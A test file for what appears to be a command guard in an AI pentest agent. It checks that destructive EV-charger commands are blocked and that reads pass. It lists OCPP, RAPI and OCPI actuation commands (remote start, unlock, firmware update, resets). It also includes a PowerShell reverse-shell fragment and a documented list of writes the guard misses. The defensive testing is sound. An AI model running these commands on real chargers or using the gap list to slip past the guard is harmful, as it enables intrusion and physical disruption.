"""EV charging — defence in depth: the executor refuses the OBVIOUS expression of an operational write / actuation
(OCPP CALL frame, non-get RAPI, HTTP write to an OCPI / OpenEVSE / CitrineOS write path) before any byte reaches the
wire. Reads and observations pass. This is a check on command text, NOT a security boundary: it is bypassable by
rephrasing, and KNOWN_GAPS below lists EV writes it deliberately does not catch because the same command shape is an
ordinary IT pentest request (see test_guard_it_no_false_positive).

The executor test uses a mocked Docker client and asserts the refused command never reaches it.
"""
from unittest.mock import MagicMock

import pytest

from src.execution_guard import classify
from src.tools.core.executor import GenericExecutor

# Operational writes / physical actuation / state changes — must be refused (label "ev-destructive-operation").
EV_DESTRUCTIVE = [
    # OCPP actuation / configuration, as a CALL payload over websocat / python
    """printf '[2,"1","RequestStartTransaction",{"idToken":{"idToken":"X","type":"ISO14443"},"evseId":1}]' | websocat ws://172.32.0.10:8081/CP1""",
    """printf '[2,"1","RemoteStartTransaction",{"idTag":"X"}]' | websocat ws://t/CP1""",
    """echo '[2,"9","Reset",{"type":"Immediate"}]' | websocat ws://t/CP1""",
    """python3 -c "import ws; ws.send('[2,\\"1\\",\\"UnlockConnector\\",{}]')" """,
    """printf '[2,"2","UpdateFirmware",{"location":"http://x/fw.bin"}]' | websocat ws://t/CP1""",
    """printf '[2,"3","SetChargingProfile",{}]' | websocat ws://t/CP1""",
    """printf '[2,"4","ChangeAvailability",{"operationalStatus":"Inoperative"}]' | websocat ws://t/CP1""",
    """printf '[2,"5","InstallCertificate",{}]' | websocat ws://t/CP1""",
    # RAPI write / set / reset commands (serial-over-TCP bridge or /r)
    "curl -s 'http://172.34.0.20:8000/r?json=1&rapi=%24FR'",
    "printf '$FE 1\\r' | nc 172.34.0.20 8023",
    "curl -s 'http://evse/r?rapi=$SC 6 1'",
    "echo '$FD*XX' | websocat tcp:172.34.0.20:8023",
    # EVSE local write endpoints with a write method / a body
    "curl -s -X POST http://172.34.0.21:8000/override -d '{\"state\":\"active\"}'",
    "curl -s http://evse/override --data '{\"charge_current\":32}'",
    "curl -s -X POST 'http://172.32.0.10:8080/commands/setStationPassword?tenantId=1' -d '{}'",
    # OCPI state-changing calls
    "curl -s -X DELETE http://172.32.0.20:8085/ocpi/2.2.1/sessions/LAB-1",
    "curl -s -X PUT http://172.32.0.20:8085/ocpi/2.2.1/tokens/US/TST/X -d '{}'",
    "curl -s -X PATCH http://cpo/ocpi/2.2.1/sessions/1 -d '{}'",
    "curl -s -X POST http://cpo/ocpi/2.2.1/credentials -H 'Authorization: Token abc' -d '{}'",
    "curl -s -X POST http://cpo/ocpi/2.2.1/commands/START_SESSION -d '{}'",
    # CitrineOS admin REST that commands a station / writes a variable
    "curl -s -X POST http://172.32.0.10:8080/evdriver/remoteStartTransaction -d '{}'",
    # ── adversarial review: implicit POST/PUT (no -X), long --request, upload, wget, fully %-encoded RAPI, more OCPP ──
    "curl --data '{\"token\":\"x\"}' https://csms/ocpi/2.2/commands/START_SESSION",
    "curl --request PUT https://csms/ocpi/2.2/locations/DE/ABC --data '{}'",
    "curl -T loc.json https://csms/ocpi/2.2/locations/DE/ABC",
    "curl --data-raw 'state=active&charge_current=48' http://10.0.0.5/override",
    "curl -d 'state=disabled' http://10.0.0.5/override",
    "wget --post-data='state=disabled' http://10.0.0.5/override",
    "curl 'http://10.0.0.5/r?json=1&rapi=%24%46%52'",
    "curl 'http://10.0.0.5/r?json=1&rapi=%24%53%43 48'",
    """printf '[2,"id","DataTransfer",{"vendorId":"X","messageId":"setLimit","data":"48A"}]' | websocat ws://t/CP1""",
    """printf '[2,"id","CertificateSigned",{"certificateChain":"..."}]' | websocat ws://t/CP1""",
    """printf '[2,"id","SetDisplayMessage",{"message":{}}]' | websocat ws://t/CP1""",
    "curl -d 'u=admin' -X POST http://172.32.0.10:8080/ocpi/2.2.1/credentials",
    # ── generic write segments (/restart, /reset, /commands) count only under an EV protocol API prefix ──
    "curl -s -X POST http://citrineos:8080/ocpp/2.0.1/provisioning/reset -d '{\"type\":\"Immediate\"}'",
    "curl --request POST https://cpo.example/ocpi/2.2.1/sessions/1/commands --data '{}'",
    "bash -c 'curl -s -X DELETE https://cpo/ocpi/2.2.1/tokens/X'",
    "printf '$SC 6 1\\r' | socat - TCP:172.34.0.20:8023",
]

# Known, documented gaps: EV writes that name no EV context (bare IP + a path that is also an IT endpoint). Matching
# them would refuse `curl -X POST http://jenkins:8080/restart` & co. on every IT campaign, so they are accepted as
# not caught here; the EV specialists' doctrine and the operator's scope cover them, not this regex.
# Host names are never context (an EV vendor's web site or a CSMS web app is an ordinary IT target), so
# OpenEVSE / CitrineOS generic endpoints at a named host are gaps too.
KNOWN_GAPS = [
    "curl --data '{}' https://csms/data/monitoring/variableMonitoring",
    "curl --request POST https://csms/commands/CP1 --data '{}'",
    "curl -X POST http://openevse.local/restart",
    "curl --json '{\"type\":\"Hard\"}' http://evse-lab:8000/restart",
    "curl -s -X POST http://citrineos:8080/commands/reset -d '{}' -H 'X-Tenant: 1'",
    "curl -X POST http://172.34.0.20:8000/restart",
    "curl --json '{\"type\":\"Hard\"}' http://10.0.0.5/restart",
]

# Reads / observations / enumeration — must NOT be blocked as EV-destructive.
EV_SAFE = [
    # OCPP read-class messages (boot / heartbeat / authorize / status / meter are observations)
    """printf '[2,"1","BootNotification",{"reason":"PowerUp","chargingStation":{"model":"M","vendorName":"V"}}]' | websocat ws://172.32.0.10:8081/CP1""",
    """printf '[2,"2","Heartbeat",{}]' | websocat ws://t/CP1""",
    """printf '[2,"3","Authorize",{"idToken":{"idToken":"X","type":"ISO14443"}}]' | websocat ws://t/CP1""",
    # RAPI get-commands are reads
    "curl -s 'http://172.34.0.20:8000/r?json=1&rapi=%24GS'",
    "curl -s 'http://evse/r?rapi=$GE'",
    # EVSE and OCPI GETs
    "curl -s http://172.34.0.21:8000/config",
    "curl -s http://172.34.0.20:8000/status",
    "curl -s http://172.32.0.20:8085/ocpi/2.2.1/sessions?offset=0&limit=5",
    "curl -s http://172.32.0.20:8085/ocpi/versions/1 -H 'Authorization: Token abc'",
    # OCPI real-time authorize is a read-ish token check (POST /authorize is allowed; not a credentials/commands write)
    "curl -s -X POST http://cpo/ocpi/2.2.1/tokens/US/TST/X/authorize -d '{}'",
    # recon / discovery
    "naabu -host 172.32.0.10 -p 8080,8081,8443,8444 -timeout 1500",
    "testssl.sh --quiet 172.32.0.10:8443",
    "nuclei -u http://172.32.0.10:8080 -tags exposure,misconfig",
    "curl -s -X POST http://172.32.0.10:8080/login -d 'u=a&p=b'",     # auth probe, not an EV actuation
    "curl -d 'user=admin&pass=x' http://172.32.0.10:8080/auth/login", # implicit-POST auth probe, not an EV path
    "grep -rniE 'ocpp_authkey|password' ./squashfs-root/etc",
    # ── adversarial review: recon / loot analysis that NAMES an action word must NOT be blocked ──
    "grep -ri UnlockConnector /loot/ocpp-capture.json",
    "curl -s http://10.0.0.5/config | grep -i SetChargingProfile",
    "echo testing whether ReserveNow is exposed",
    "curl -s 'http://10.0.0.5/r?json=1&rapi=%24%47%53'",             # %24%47%53 = $GS, a get
    "curl -s http://172.32.0.20:8085/ocpi/2.2.1/sessions?date_from=2026-01-01",  # GET with a query, read
    # shell / PowerShell variables are never RAPI frames
    "echo $SA",
    "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444);$sm=$client.GetStream()\"",
    "curl -s 'http://t/api?filter=%24SA'",
]


@pytest.mark.parametrize("command", EV_DESTRUCTIVE)
def test_ev_destructive_commands_are_blocked(command):
    v = classify(command)
    assert v.blocked and v.label == "ev-destructive-operation", (command, v.label)


@pytest.mark.parametrize("command", EV_SAFE)
def test_ev_reads_are_not_blocked(command):
    assert classify(command).label != "ev-destructive-operation", command


@pytest.mark.parametrize("command", EV_DESTRUCTIVE)
def test_executor_refuses_ev_destructive_without_touching_docker(command):
    docker = MagicMock()
    out = GenericExecutor(docker).execute(command)
    assert out.execution_result.status == "failed"
    assert "ev-destructive-operation" in out.execution_result.stderr or "Blocked pattern" in out.execution_result.stderr
    docker.execute_command.assert_not_called()
    assert not docker.method_calls


@pytest.mark.parametrize("command", KNOWN_GAPS)
def test_known_gaps_are_documented_not_caught(command):
    """Pins the documented limit: closing it would refuse ordinary IT commands (no EV context in the text)."""
    assert classify(command).label != "ev-destructive-operation", command


# Qualification 02/12/2026: an EV agent sent POST probes to an OCPI module (/ocpi/2.2.1/sessions). OCPI is read with GET
# only; any write intent toward an OCPI path is refused (EV writes are disabled in this version).
import pytest as _pytest


@_pytest.mark.parametrize("cmd", [
    "curl -s -X POST http://172.47.0.50:8085/ocpi/2.2.1/sessions -d '{}'",
    "curl -s http://cpo.lab/ocpi/cpo/2.2.1/tokens/US/TST/T1 --data '{\"valid\":false}'",
    "curl -s -X POST -H 'Authorization: Token x' http://cpo.lab/ocpi/emsp/2.2.1/locations",
    "wget -q --post-data='{}' http://cpo.lab/ocpi/2.2.1/cdrs",
])
def test_any_write_to_an_ocpi_module_is_refused(cmd):
    from src.execution_guard import classify
    assert classify(cmd).blocked, cmd


@_pytest.mark.parametrize("cmd", [
    "curl -s http://172.47.0.50:8085/ocpi/2.2.1/sessions",
    "curl -s -H 'Authorization: Token x' http://cpo.lab/ocpi/versions/1",
])
def test_ocpi_reads_still_pass(cmd):
    from src.execution_guard import classify
    assert not classify(cmd).blocked, cmd
